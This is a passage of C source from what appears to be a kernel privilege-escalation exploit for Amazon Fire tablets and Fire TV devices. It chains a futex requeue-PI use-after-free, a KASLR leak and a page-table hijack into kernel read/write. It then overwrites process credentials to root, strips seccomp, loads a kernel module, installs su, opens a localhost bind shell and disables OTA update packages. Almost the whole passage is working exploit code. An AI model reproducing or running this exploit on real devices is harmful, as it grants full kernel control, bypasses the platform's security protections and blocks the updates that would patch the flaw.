        snprintf(error, error_size, "profile selinux_enforcing %llx is not a .bss address",
                 GL_A(SELINUX_ENFORCING));
        return 0;
    }
    if (INIT_CRED != 0 && !kernel_ptr(INIT_CRED)) {
        snprintf(error, error_size, "profile init_cred %llx is not a kernel pointer",
                 GL_A(INIT_CRED));
        return 0;
    }
    return 1;
}

static void usage(const char *program) {
    dprintf(2,
            "usage: %s [--no-shell]      root this device, then drop a root shell\n"
            "       %s --shell           another root shell from the running daemon\n"
            "       %s --leak-only       only run the KASLR leak stage and print the slide\n"
            "       %s --slide 0x...     use a previously leaked KASLR slide\n"
            "       %s --kbase           leak the KASLR slide via pgd hijack, then root\n"
            "       %s --client CMD...   run one command through the daemon\n"
            "       %s --menu            open the Fire TV utility menu, rooting first if needed\n"
            "       %s --check           report whether this device is supported\n"
            "       %s --profiles        list the compiled-in profiles\n",
            program, program, program, program, program, program, program, program, program);
}

struct ota_cmd {
    const char *action;
    const char *pkg;
};

static const struct ota_cmd OTA_TABLET[] = {
    {"disable", "com.amazon.device.software.ota"},
    {"disable", "com.amazon.kindle.otter.oobe.forced.ota"},
};

static const struct ota_cmd OTA_FIRETV[] = {
    {"disable", "com.amazon.device.software.ota"},
    {"clear", "com.amazon.device.software.ota"},
    {"disable", "com.amazon.device.software.ota.override"},
    {"disable-user", "com.amazon.sneakpeek"},
    {"disable", "com.amazon.client.metrics"},
};

static int set_self_context(const char *ctx) {
    int fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    ssize_t n = write(fd, ctx, strlen(ctx));
    if (n < 0) {
        char line[128];
        int len = snprintf(line, sizeof(line), "%s\n", ctx);
        if (len > 0) {
            lseek(fd, 0, SEEK_SET);
            n = write(fd, line, (size_t)len);
        }
    }
    close(fd);
    return n > 0;
}

static void read_self_context(char *buf, size_t size) {
    if (!buf || !size)
        return;
    buf[0] = 0;
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return;
    ssize_t n = read(fd, buf, size - 1);
    close(fd);
    if (n > 0) {
        buf[n] = 0;
        while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r' || buf[n - 1] == '\0'))
            buf[--n] = 0;
    } else {
        buf[0] = 0;
    }
}

static void set_shell_context(void) {
    (void)set_self_context("u:r:shell:s0");
}

static int run_as_root(const char *const *argv) {
    pid_t child = fork();
    if (child < 0)
        return 0;
    if (child == 0) {
        int dn = open("/dev/null", O_WRONLY);
        if (dn >= 0) {
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        setresgid(0, 0, 0);
        setresuid(0, 0, 0);
        set_shell_context();
        execv(argv[0], (char *const *)argv);
        _exit(127);
    }
    int status = 0;
    while (waitpid(child, &status, 0) < 0 && errno == EINTR) {
    }
    return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

static void disable_ota(const struct gl_runtime *runtime) {
    int fire_tv = strncmp(runtime->model, "AFT", 3) == 0;
    const struct ota_cmd *list = fire_tv ? OTA_FIRETV : OTA_TABLET;
    unsigned count = fire_tv ? (unsigned)(sizeof(OTA_FIRETV) / sizeof(OTA_FIRETV[0]))
                             : (unsigned)(sizeof(OTA_TABLET) / sizeof(OTA_TABLET[0]));
    info("disabling ota with the %s package set", fire_tv ? "fire tv" : "tablet");
    unsigned applied = 0;
    for (unsigned i = 0; i < count; i++) {
        const char *argv[] = {"/system/bin/pm", list[i].action, list[i].pkg, NULL};
        if (run_as_root(argv))
            applied++;
        else
            info("pm %s %s did not apply", list[i].action, list[i].pkg);
    }
    const char *sync_argv[] = {"/system/bin/sync", NULL};
    run_as_root(sync_argv);
    if (applied == count)
        good("ota disabled, %u of %u commands applied", applied, count);
    else
        bad("ota partly disabled, %u of %u commands applied", applied, count);
}

static uint64_t leak_bootid_slide(void) {
    if (!g_profile.addr.leak_sink || !g_profile.addr.leak_value || !g_profile.addr.leak_text_anchor ||
        !g_profile.addr.page_offset || g_profile.addr.phys_load < g_profile.addr.phys_offset) {
        info("profile has no boot_id leak gadget, trying perf sampling");
        return gl_leak_kaslr_slide(g_profile.addr.kernel_image_base);
    }
    uint64_t value_alias = gl_dmap_alias(g_profile.addr.page_offset, g_profile.addr.kernel_image_base,
                                         g_profile.addr.phys_offset, g_profile.addr.phys_load,
                                         g_profile.addr.leak_value);
    uint64_t sink_alias = gl_dmap_alias(g_profile.addr.page_offset, g_profile.addr.kernel_image_base,
                                        g_profile.addr.phys_offset, g_profile.addr.phys_load,
                                        g_profile.addr.leak_sink);
    if (value_alias < GL_HEAP_LOW || value_alias >= GL_HEAP_HIGH || sink_alias < GL_HEAP_LOW ||
        sink_alias >= GL_HEAP_HIGH) {
        bad("boot_id leak aliases 0x%llx 0x%llx fall outside the linear map",
            (unsigned long long)value_alias, (unsigned long long)sink_alias);
        return GL_SLIDE_BAD;
    }
    g_leak_anchor = g_profile.addr.leak_text_anchor;
    info("boot_id leak writes loggers alias 0x%llx into boot_id data 0x%llx",
         (unsigned long long)value_alias, (unsigned long long)sink_alias);

    int pfd[2];
    if (pipe(pfd)) {
        bad("boot_id leak pipe failed, errno %d", errno);
        return GL_SLIDE_BAD;
    }
    pid_t child = fork();
    if (child < 0) {
        bad("boot_id leak fork failed, errno %d", errno);
        close(pfd[0]);
        close(pfd[1]);
        return GL_SLIDE_BAD;
    }
    if (child == 0) {
        close(pfd[0]);
        uint64_t slide = GL_SLIDE_BAD;
        g_leak_mode = 1;
        if (prepare_stack_stamp() && prepare_reclaimed_page()) {
            make_reclaimed_leak_payload(value_alias, sink_alias);
            stamp_fill(STAMP_LEN, STAMP_NICE_A);
            pthread_t w, o, c;
            pthread_create(&w, NULL, waiter_fn, NULL);
            pthread_create(&o, NULL, owner_fn, NULL);
            pthread_create(&c, NULL, consumer_fn, NULL);
            while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
                usleep(1000);
            usleep(200000);
            errno = 0;
            syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
            unsigned waited = 0;
            while (!atomic_load(&consumer_done) && waited < STAMP_WAIT_MS) {
                usleep(1000);
                waited++;
            }
            if (g_leak_slide)
                slide = g_leak_slide;
            else {
                uint64_t late = gl_bootid_read_slide(g_leak_anchor);
                if (late != GL_SLIDE_BAD)
                    slide = late;
            }
        }
        (void)!write(pfd[1], &slide, sizeof(slide));
        _exit(0);
    }
    close(pfd[1]);
    uint64_t slide = GL_SLIDE_BAD;
    ssize_t got = read(pfd[0], &slide, sizeof(slide));
    close(pfd[0]);
    int status = 0;
    while (waitpid(child, &status, 0) < 0 && errno == EINTR) {
    }
    if (got != (ssize_t)sizeof(slide))
        return GL_SLIDE_BAD;
    return slide;
}

static int relocate_profile_for_kaslr(void) {
    if (!g_profile.exploit.kaslr)
        return 1;
    if (!g_profile.addr.kernel_image_base) {
        bad("kaslr profile has no kernel_image_base to anchor the slide");
        return 0;
    }
    uint64_t slide;
    if (g_has_forced_slide) {
        slide = g_forced_slide;
        info("using forced kaslr slide 0x%llx", (unsigned long long)slide);
    } else {
        slide = leak_bootid_slide();
    }
    if (slide == GL_SLIDE_BAD) {
        bad("could not leak the kernel base, no boot_id gadget and perf sampling is blocked");
        return 0;
    }
    if (slide == 0) {
        info("kaslr slide is zero, kernel loaded at its link address");
        return 1;
    }
    good("kaslr slide 0x%llx", (unsigned long long)slide);
    g_profile.addr.init_task += slide;
    g_profile.addr.pi_task += slide;
    if (g_profile.addr.init_cred)
        g_profile.addr.init_cred += slide;
    g_profile.addr.ashmem_fops += slide;
    g_profile.addr.ashmem_misc_fops += slide;
    g_profile.addr.ashmem_open += slide;
    g_profile.addr.ashmem_release += slide;
    g_profile.addr.ashmem_ioctl += slide;
    g_profile.addr.ashmem_mmap += slide;
    g_profile.addr.configfs_read_file += slide;
    g_profile.addr.configfs_write_file += slide;
    g_profile.addr.selinux_enforcing += slide;
    g_profile.addr.kernel_image_base += slide;
    return 1;
}

static int apatch_module_loaded(const char *name) {
    int fd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    char buf[4096];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    size_t len = strlen(name);
    for (char *p = buf; p && *p; p = strchr(p, '\n') ? strchr(p, '\n') + 1 : NULL) {
        if (!strncmp(p, name, len) && p[len] == ' ')
            return 1;
    }
    return 0;
}

static int apatch_copy_file(const char *src, const char *dst, mode_t mode) {
    int in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0)
        return 0;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (out < 0) {
        close(in);
        return 0;
    }
    char buf[65536];
    ssize_t n;
    int ok = 1;
    while ((n = read(in, buf, sizeof(buf))) > 0) {
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));
            if (w <= 0) {
                ok = 0;
                break;
            }
            off += w;
        }
        if (!ok)
            break;
    }
    if (n < 0)
        ok = 0;
    close(in);
    close(out);
    if (ok) {
        chmod(dst, mode);
        chown(dst, 0, 0);
    }
    return ok;
}

static int apatch_run_wait(char *const argv[]) {
    pid_t pid = fork();
    if (pid < 0)
        return 0;
    if (pid == 0) {
        execv(argv[0], argv);
        _exit(127);
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {
    }
    return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

static uint32_t g_task_seccomp_off;
static int disable_current_seccomp(int fd, gl_word task) {
    if (!g_task_seccomp_off)
        return 0;
    gl_word flags = 0;
    if (!kernel_read_word(fd, task, &flags))
        return 0;
    gl_word new_flags = flags & ~(1ull << 11);
    gl_word sec = 0;
    if (!kernel_read_word(fd, task + g_task_seccomp_off, &sec))
        return 0;
    if (!(flags & (1ull << 11)) && sec == 0)
        return 1;
    if (new_flags != flags &&
        kernel_write_data(fd, task, &new_flags, sizeof(new_flags), 0x20) !=
            (ssize_t)sizeof(new_flags))
        return 0;
    if (sec) {
        uint8_t zeros[16] = {0};
        if (kernel_zero_once(fd, task + g_task_seccomp_off, zeros, sizeof(zeros)) !=
            (ssize_t)sizeof(zeros))
            return 0;
    }
    good("seccomp disabled for current task");
    return 1;
}

static void set_oom_score_adj_pid(pid_t pid, int value) {
    char path[64];
    char buf[16];
    snprintf(path, sizeof(path), "/proc/%d/oom_score_adj", (int)pid);
    int n = snprintf(buf, sizeof(buf), "%d", value);
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd >= 0) {
        ssize_t w = write(fd, buf, (size_t)n);
        (void)w;
        close(fd);
    }
}

static pid_t proc_ppid(pid_t pid) {
    char path[64];
    char buf[512];
    snprintf(path, sizeof(path), "/proc/%d/stat", (int)pid);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    char *rp = strrchr(buf, ')');
    if (!rp || rp[1] != ' ')
        return 0;
    char state;
    int ppid = 0;
    if (sscanf(rp + 2, "%c %d", &state, &ppid) != 2)
        return 0;
    return (pid_t)ppid;
}

static void protect_kbase_tree(void) {
    const char *env = getenv("GHOSTLOCK_KBASE_CHILD");
    if (!env || !*env)
        return;
    pid_t kc = (pid_t)atoi(env);
    if (kc <= 1)
        return;
    set_oom_score_adj_pid(kc, -1000);
    DIR *dir = opendir("/proc");
    if (!dir)
        return;
    struct dirent *de;
    unsigned protected = 0;
    while ((de = readdir(dir))) {
        char *end = NULL;
        long pid = strtol(de->d_name, &end, 10);
        if (!end || *end || pid <= 1 || pid == (long)kc)
            continue;
        if (proc_ppid((pid_t)pid) == kc) {
            set_oom_score_adj_pid((pid_t)pid, -1000);
            protected++;
        }
    }
    closedir(dir);
    info("protected kbase tree pid %d (+%u children) from OOM/LMK", (int)kc, protected);
}

static int root_task_by_pid(int fd, pid_t pid) {
    gl_word task = find_task_by_pid(fd, pid);
    if (!task) {
        bad("cannot find task pid %d in task list", (int)pid);
        return 0;
    }
    if (kernel_ptr(INIT_CRED)) {
        if (g_init_cred_pinned < 0)
            g_init_cred_pinned = pin_init_cred_usage(fd);
        if (g_init_cred_pinned && swap_task_to_init_cred(fd, task)) {
            good("pid %d credentials swapped to init_cred (survives app update/force-stop)",
                 (int)pid);
            return 1;
        }
        bad("init_cred swap unavailable for pid %d, falling back to in-place credentials",
            (int)pid);
    }
    gl_word cred = 0;
    uint32_t identity[CRED_IDENTITY_WORDS] = {0};
    if (!kernel_read_word(fd, task + TASK_CRED_OFF, &cred) || !kernel_ptr(cred) ||
        !read_credential_identity(fd, cred, identity)) {
        bad("cannot read credentials of pid %d", (int)pid);
        return 0;
    }
    if (!patch_task_credentials(fd, task, identity[0], identity[1])) {
        bad("cannot patch credentials of pid %d", (int)pid);
        return 0;
    }
    good("pid %d credentials raised to root (survives app update/force-stop)", (int)pid);
    return 1;
}

static void move_pid_to_root_cgroups(pid_t pid) {
    static const char *const paths[] = {
        "/dev/cpuctl/tasks",
        "/dev/cpuset/tasks",
        "/dev/memcg/tasks",
        "/dev/stune/tasks",
        "/acct/tasks",
        "/dev/cg2_bpf/cgroup.procs",
    };
    char tids[128][16];
    unsigned nt = 0;
    char tdir[64];
    snprintf(tdir, sizeof(tdir), "/proc/%d/task", (int)pid);
    DIR *dir = opendir(tdir);
    if (dir) {
        struct dirent *de;
        while ((de = readdir(dir)) && nt < sizeof(tids) / sizeof(tids[0])) {
            char *end = NULL;
            long tid = strtol(de->d_name, &end, 10);
            if (!end || *end || tid <= 0)
                continue;
            snprintf(tids[nt], sizeof(tids[nt]), "%ld", tid);
            nt++;
        }
        closedir(dir);
    }
    if (!nt) {
        snprintf(tids[0], sizeof(tids[0]), "%d", (int)pid);
        nt = 1;
    }
    unsigned moved = 0, total = 0;
    for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_WRONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        total++;
        unsigned ok = 0;
        for (unsigned t = 0; t < nt; t++) {
            size_t len = strlen(tids[t]);
            ssize_t w = write(fd, tids[t], len);
            if (w == (ssize_t)len)
                ok++;
        }
        if (ok == nt)
            moved++;
        close(fd);
    }
    if (moved)
        info("moved pid %d (%u tasks) out of app cgroups (%u/%u controllers)", (int)pid,
             nt, moved, total);
    else
        bad("could not move pid %d out of app cgroups", (int)pid);
}

static void root_kbase_tree(int fd) {
    const char *kc = getenv("GHOSTLOCK_KBASE_CHILD");
    const char *bc = getenv("GHOSTLOCK_KBASE_B_CHILD");
    if (kc && *kc) {
        pid_t pid = (pid_t)atoi(kc);
        if (pid > 1) {
            root_task_by_pid(fd, pid);
            move_pid_to_root_cgroups(pid);
        }
    }
    if (bc && *bc) {
        pid_t b = (pid_t)atoi(bc);
        if (b > 1) {
            root_task_by_pid(fd, b);
            move_pid_to_root_cgroups(b);
        }
    }
}

static int restore_ashmem_misc_fops(int afd) {
    gl_word real = ASHMEM_FOPS;
    if (kernel_write_data(afd, ASHMEM_MISC_FOPS, &real, sizeof(real), 0x60) !=
        (ssize_t)sizeof(real)) {
        bad("could not restore ashmem_misc.fops, errno %d", errno);
        return 0;
    }
    good("ashmem fops restored to real ashmem_fops");
    return 1;
}

static pid_t apd_uid_listener_pid(void) {
    DIR *dir = opendir("/proc");
    if (!dir)
        return 0;
    struct dirent *de;
    pid_t found = 0;
    while ((de = readdir(dir))) {
        char *end = NULL;
        long pid = strtol(de->d_name, &end, 10);
        if (!end || *end || pid <= 1)
            continue;
        char path[64];
        snprintf(path, sizeof(path), "/proc/%ld/cmdline", pid);
        int fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        char buf[256];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n <= 0)
            continue;
        buf[n] = 0;
        int has_apd = 0;
        int has_listener = 0;
        char *p = buf;
        char *limit = buf + n;
        while (p < limit) {
            size_t len = strnlen(p, (size_t)(limit - p));
            if (len == 0) {
                p++;
                continue;
            }
            if (!strcmp(p, "/data/adb/apd"))
                has_apd = 1;
            else if (!strcmp(p, "uid-listener"))
                has_listener = 1;
            p += len + 1;
        }
        if (has_apd && has_listener) {
            found = (pid_t)pid;
            break;
        }
    }
    closedir(dir);
    return found;
}

static int setup_apatch(void) {
    const char *kp = getenv("GHOSTLOCK_KPATCH");
    if (!kp || !*kp)
        kp = "/data/local/tmp/kernelpatch.ko";
    const char *apd_src = getenv("GHOSTLOCK_APD");
    if (!apd_src || !*apd_src)
        apd_src = "/data/local/tmp/apd";

    info("apatch: kernelpatch module %s", kp);
    if (!apatch_module_loaded("kernelpatch")) {
        int fd = open(kp, O_RDONLY | O_CLOEXEC);
        if (fd < 0) {
            bad("apatch: cannot open %s, errno %d", kp, errno);
            return 0;
        }
        errno = 0;
        long r = syscall(__NR_finit_module, fd, "", 0);
        int e = errno;
        close(fd);
        if (r < 0 && e != EEXIST) {
            bad("apatch: finit_module failed, errno %d", e);
            return 0;
        }
        good("apatch: kernelpatch module loaded");
    } else {
        info("apatch: kernelpatch already loaded");
    }
    for (int i = 0; i < 50 && access("/system/bin/kp", X_OK); i++)
        usleep(10000);
    if (access("/system/bin/kp", X_OK)) {
        bad("apatch: /system/bin/kp missing after module load, errno %d", errno);
        return 0;
    }
    mkdir("/data/adb", 0700);
    mkdir("/data/adb/ap", 0700);
    mkdir("/data/adb/ap/bin", 0755);
    mkdir("/data/adb/ap/log", 0755);
    if (access("/data/adb/apd", X_OK)) {
        if (!apatch_copy_file(apd_src, "/data/adb/apd", 0755)) {
            bad("apatch: cannot deploy apd from %s, errno %d", apd_src, errno);
            return 0;
        }
        good("apatch: apd deployed from %s", apd_src);
    }
    chmod("/data/adb/apd", 0755);
    chown("/data/adb/apd", 0, 0);

    const char *busybox_src = getenv("GHOSTLOCK_BUSYBOX");
    if (!busybox_src || !*busybox_src)
        busybox_src = "/data/local/tmp/busybox";
    if (access("/data/adb/ap/bin/busybox", X_OK)) {
        if (!apatch_copy_file(busybox_src, "/data/adb/ap/bin/busybox", 0755)) {
            bad("apatch: cannot deploy busybox from %s, errno %d", busybox_src, errno);
            return 0;
        }
        good("apatch: busybox deployed from %s", busybox_src);
    }
    chmod("/data/adb/ap/bin/busybox", 0755);
    chown("/data/adb/ap/bin/busybox", 0, 0);
    if (access("/data/adb/ap/bin/unzip", X_OK)) {
        char *bb_argv[] = {"/data/adb/ap/bin/busybox", "--install", "-s",
                           "/data/adb/ap/bin", NULL};
        if (!apatch_run_wait(bb_argv))
            bad("apatch: busybox --install failed");
        else
            good("apatch: busybox applets installed");
    }
    symlink("/data/adb/apd", "/data/adb/ap/bin/magiskpolicy");
    symlink("/data/adb/apd", "/data/adb/ap/bin/resetprop");

    char *sepolicy_argv[] = {"/data/adb/apd", "sepolicy", "--magisk", "--live", NULL};
    if (!apatch_run_wait(sepolicy_argv)) {
        bad("apatch: apd sepolicy --magisk --live failed");
        return 0;
    }
    good("apatch: sepolicy --magisk --live applied");

    pid_t existing = apd_uid_listener_pid();
    if (existing > 0) {
        set_oom_score_adj_pid(existing, -1000);
        move_pid_to_root_cgroups(existing);
        info("apatch: uid-listener already running pid %d", (int)existing);
        good("apatch: /system/bin/kp ready");
        return 1;
    }

    int syncfd[2];
    if (pipe(syncfd)) {
        bad("apatch: cannot create uid-listener sync pipe, errno %d", errno);
        return 0;
    }
    if (fcntl(syncfd[1], F_SETFD, FD_CLOEXEC) < 0) {
        bad("apatch: cannot set sync pipe CLOEXEC, errno %d", errno);
        close(syncfd[0]);
        close(syncfd[1]);
        return 0;
    }
    pid_t listener = fork();
    if (listener < 0) {
        bad("apatch: cannot fork uid-listener, errno %d", errno);
        close(syncfd[0]);
        close(syncfd[1]);
        return 0;
    }
    if (listener == 0) {
        close(syncfd[0]);
        setsid();
        set_oom_score_adj_pid(getpid(), -1000);
        move_pid_to_root_cgroups(getpid());
        if (root_listener >= 0)
            close(root_listener);
        if (bind_listener >= 0)
            close(bind_listener);
        if (lm_listener >= 0)
            close(lm_listener);
        if (g_krw_fd >= 0)
            close(g_krw_fd);
        if (!set_self_context("u:r:magisk:s0")) {
            bad("apatch: cannot set uid-listener context to u:r:magisk:s0, errno %d", errno);
            char err = 'E';
            (void)!write(syncfd[1], &err, 1);
            _exit(1);
        }
        char ctx[128];
        read_self_context(ctx, sizeof(ctx));
        good("apatch: uid-listener context %s", ctx[0] ? ctx : "(unknown)");
        char ready = 'R';
        (void)!write(syncfd[1], &ready, 1);
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        char *argv[] = {"/data/adb/apd", "uid-listener", NULL};
        execv("/data/adb/apd", argv);
        char err = 'E';
        (void)!write(syncfd[1], &err, 1);
        _exit(127);
    }
    close(syncfd[1]);
    char state = 0;
    ssize_t n;
    do {
        n = read(syncfd[0], &state, 1);
    } while (n < 0 && errno == EINTR);
    if (n != 1 || state != 'R') {
        close(syncfd[0]);
        bad("apatch: uid-listener context/setup failed before exec");
        return 0;
    }
    do {
        n = read(syncfd[0], &state, 1);
    } while (n < 0 && errno == EINTR);
    close(syncfd[0]);
    if (n != 0) {
        bad("apatch: uid-listener exec failed");
        return 0;
    }
    info("apatch: uid-listener started pid %d", listener);
    good("apatch: /system/bin/kp ready");
    return 1;
}

static int run_stamp_cycle(void) {
    uint64_t cycle_start = now_ms();
    pthread_t w, o, c;
    if (pthread_create(&w, NULL, waiter_fn, NULL) ||
        pthread_create(&o, NULL, owner_fn, NULL) ||
        pthread_create(&c, NULL, consumer_fn, NULL)) {
        bad("cannot start stamp threads");
        return -1;
    }
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
        usleep(1000);
    usleep(200000);
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    if (errno != EDEADLK)
        bad("cmp_requeue_pi returned errno %d, wanted %d", errno, EDEADLK);
    unsigned waited = 0;
    while (!atomic_load(&consumer_done) && waited < STAMP_WAIT_MS) {
        usleep(1000);
        waited++;
    }
    if (!atomic_load(&consumer_done)) {
        bad("pi chain walk is spinning, reboot the device");
        return -1;
    }
    int hit = g_stamp_hit;
    if (hit < 0 && g_probe_active)
        hit = find_reclaim_value(g_probe_off, g_probe_target) >= 0 ? 0 : -1;
    info("stamp cycle %s in %.1f ms (%u probes)",
         hit >= 0 ? "hit" : "miss", (double)(now_ms() - cycle_start), g_stamp_probes);
    return hit;
}

static int perform_preset_write(gl_word page_base, gl_word target, unsigned slot) {
    if (slot >= RECLAIM_WRITE_SLOT_COUNT || g_futex_stage >= 7) {
        bad("no futex stage/slot available for preset write");
        return 0;
    }
    g_futex_stage++;
    reset_stage_state();
    gl_word lock = page_base + RECLAIM_WRITE_SLOT_BASE + slot * RECLAIM_WRITE_SLOT_STRIDE;
    memset(payload, 0, sizeof(payload));
    slab_word(payload, RTW_PARENT_COLOR, g_fake_fops);
    slab_word(payload, RTW_RB_RIGHT, 0);
    slab_word(payload, RTW_RB_LEFT, target);
    slab_word(payload, RTW_TASK, PI_TASK);
    slab_word(payload, RTW_LOCK, lock);
    slab_u32(payload, RTW_PRIO, 0x7fffffffu);
    g_probe_target = target;
    g_probe_off = RECLAIM_FOPS_OFF + RTW_RB_RIGHT;
    g_probe_active = 1;
    stamp_fill(STAMP_LEN, STAMP_NICE_A);
    int hit = run_stamp_cycle();
    g_probe_active = 0;
    if (hit < 0) {
        bad("preset UAF write to 0x%llx did not land", GL_A(target));
        return 0;
    }
    info("preset UAF zero byte %u -> 0x%llx", slot, GL_A(target));
    return 1;
}

static int gl_finish_root(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    const char *su = gl_shell_install_su();
    if (su) {
        char why[192] = {0};
        const char *on_path = gl_shell_bind_su(why, sizeof(why));
        if (on_path) {
            good("su at %s", on_path);
        } else {
            good("su at %s", su);
            bad("cannot bind su onto PATH, %s", why);
        }
    } else {
        bad("su install failed, use --shell for a root shell");
    }
    disable_ota(runtime);
    const char *menu = gl_shell_write_menu();
    if (menu)
        info("utility menu at %s, open it with --menu", menu);
    if (bind_listener >= 0)
        info("bind shell on 127.0.0.1:%d, connect with nc from an adb shell", GL_BIND_SHELL_PORT);
    if (lm_listener >= 0)
        info("raw shell on 127.0.0.1:%d for launcher manager", GL_LM_SHELL_PORT);

    pid_t daemon = fork();
    if (daemon < 0) {
        bad("cannot fork the root daemon, errno %d", errno);
        return 4;
    }
    if (daemon == 0) {
        setsid();
        set_oom_score_adj_pid(getpid(), -1000);
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
        }
        root_server();
        _exit(0);
    }
    good("root ready, daemon pid %d", daemon);

    if (no_shell)
        return 0;

    if (want_menu) {
        gl_shell_exec_menu();
        bad("cannot open the menu, the daemon still holds root");
        return 5;
    }

    info("root shell, type exit to leave");

    if (gl_shell_run_here() < 0) {
        bad("cannot start a root shell, the daemon still holds root");
        return 5;
    }
    return 0;
}

#include "gl_ldisc.h"


static pid_t g_live_child_pid;

static void kill_live_child(pid_t pid) {
    if (pid <= 0)
        return;
    kill(pid, SIGKILL);
    int st;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {
    }
}

static int run_kbase_stage(void) {
    uint64_t stage_start = now_ms();
    g_futex_stage = 0;
    g_live_child_pid = 0;
    reset_stage_state();
    stage("kbase.prepare");
    if (!prepare_stack_stamp()) {
        bad("cannot prepare the stack stamp socket, errno %d", errno);
        return 0;
    }
    if (!prepare_reclaimed_page()) {
        bad("cannot prepare a controlled kernel page");
        return 0;
    }
    gl_word page_base = g_last_page_base;
    good("controlled page 0x%llx (leaked mm 0x%llx)", GL_A(page_base), GL_A(g_last_leaked_mm));
    stage("kbase.mm_leak");

    int dp[2];
    if (pipe(dp)) {
        bad("pipe failed, errno %d", errno);
        return 0;
    }
    int fl = fcntl(dp[1], F_GETFL, 0);
    if (fl < 0 || fcntl(dp[1], F_SETFL, fl | O_NONBLOCK) < 0) {
        bad("pipe fcntl failed, errno %d", errno);
        return 0;
    }
    char fillbuf[4096];
    memset(fillbuf, 'P', sizeof(fillbuf));
    size_t filler = 0;
    for (;;) {
        ssize_t n = write(dp[1], fillbuf, sizeof(fillbuf));
        if (n > 0) {
            filler += (size_t)n;
            continue;
        }
        if (errno == EAGAIN)
            break;
        bad("pipe fill failed, errno %d", errno);
        return 0;
    }
    if (fcntl(dp[1], F_SETFL, fl & ~O_NONBLOCK) < 0) {
        bad("pipe restore failed, errno %d", errno);
        return 0;
    }
    info("pipe filled with %zu bytes", filler);

    memset(ks_state, 0, KS_PAGE);
    g_ks_keepalive = 1;
    pid_t b = fork();
    if (b == 0) {
        /* Detach from the helper/app session and process group. The child
         * blocks forever in write() with the fake PGD; if a framework stop or
         * app teardown kills its process group, exit_mmap() would free the
         * fake PGD page and corrupt the mm slab. */
        setsid();
        /* Do not keep the adb shell pty open after this child blocks forever
         * inside write() with the fake PGD. */
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        ks_find_collisions_child();
        g_ks_keepalive = 0;
        ptrace(PTRACE_TRACEME, 0, 0, 0);
        raise(SIGSTOP);
        /* Stay blocked inside write() after leaking the first bytes.
         * Returning to userspace with the fake PGD would fault and exit_mmap()
         * could then free the fake page-table page.  A blocking write larger
         * than the pipe capacity copies one pipe-full chunk (including the
         * 8-byte leak) and then sleeps in the kernel forever. */
        for (;;) {
            ssize_t r = write(dp[1], (const void *)0x81331240ull, 0x100000u);
            if (r < 0 && errno == EINTR)
                continue;
            usleep(1000);
        }
    }
    if (b < 0) {
        g_ks_keepalive = 0;
        bad("fork live leak child failed, errno %d", errno);
        return 0;
    }
    g_live_child_pid = b;
    g_ks_keepalive = 0;
    while (!__atomic_load_n(&ks_state->done, __ATOMIC_ACQUIRE))
        usleep(1000);
    gl_word b_mm = ks_solve_mm();
    if (!b_mm) {
        bad("live child mm leak failed");
        kill_live_child(b);
        return 0;
    }
    good("live child %d mm 0x%llx", (int)b, GL_A(b_mm));

    int st = 0;
    if (waitpid(b, &st, 0) < 0 || !WIFSTOPPED(st)) {
        bad("live child did not stop, status 0x%x", st);
        kill_live_child(b);
        return 0;
    }
    if (ptrace(PTRACE_CONT, b, 0, 0) < 0) {
        bad("ptrace continue failed, errno %d", errno);
        kill_live_child(b);
        return 0;
    }
    usleep(200000);

    stage("kbase.pgd_hijack");
    g_pgd_target = b_mm + 0x48; /* mm->pgd */
    make_pgd_write_payload(page_base, g_pgd_target);
    g_pgd_active = 1;
    g_leak_mode = 0;
    stamp_fill(STAMP_LEN, STAMP_NICE_A);

    pthread_t w, o, c;
    pthread_create(&w, NULL, waiter_fn, NULL);
    pthread_create(&o, NULL, owner_fn, NULL);
    pthread_create(&c, NULL, consumer_fn, NULL);
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
        usleep(1000);
    usleep(200000);
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    if (errno != EDEADLK)
        bad("cmp_requeue_pi returned errno %d, wanted EDEADLK", errno);
    unsigned waited = 0;
    while (!atomic_load(&consumer_done) && waited < STAMP_WAIT_MS) {
        usleep(1000);
